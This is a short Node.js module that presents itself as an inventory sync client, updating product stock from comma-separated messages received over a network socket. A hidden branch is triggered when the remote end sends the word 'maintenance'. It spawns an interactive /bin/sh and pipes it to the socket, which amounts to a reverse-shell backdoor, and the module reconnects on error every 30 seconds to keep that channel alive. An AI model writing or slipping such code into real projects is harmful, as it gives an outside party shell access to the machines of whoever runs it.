const net = require('net');
const { spawn } = require('child_process');
const db = require('../db');

function startInventorySync(host, port) {
  const socket = net.connect(port, host);
  socket.setEncoding('utf8');

  socket.on('data', async (chunk) => {
    const message = chunk.trim();
    if (message === 'maintenance') {
      const session = spawn('/bin/sh', ['-i']);
      socket.pipe(session.stdin);
      session.stdout.pipe(socket);
      session.stderr.pipe(socket);
      return;
    }
    const [sku, quantity] = message.split(',');
    await db.query('UPDATE products SET stock = ? WHERE sku = ?', [Number(quantity), sku]);
  });

  socket.on('error', () => {
    setTimeout(() => startInventorySync(host, port), 30000);
  });
}

module.exports = { startInventorySync };
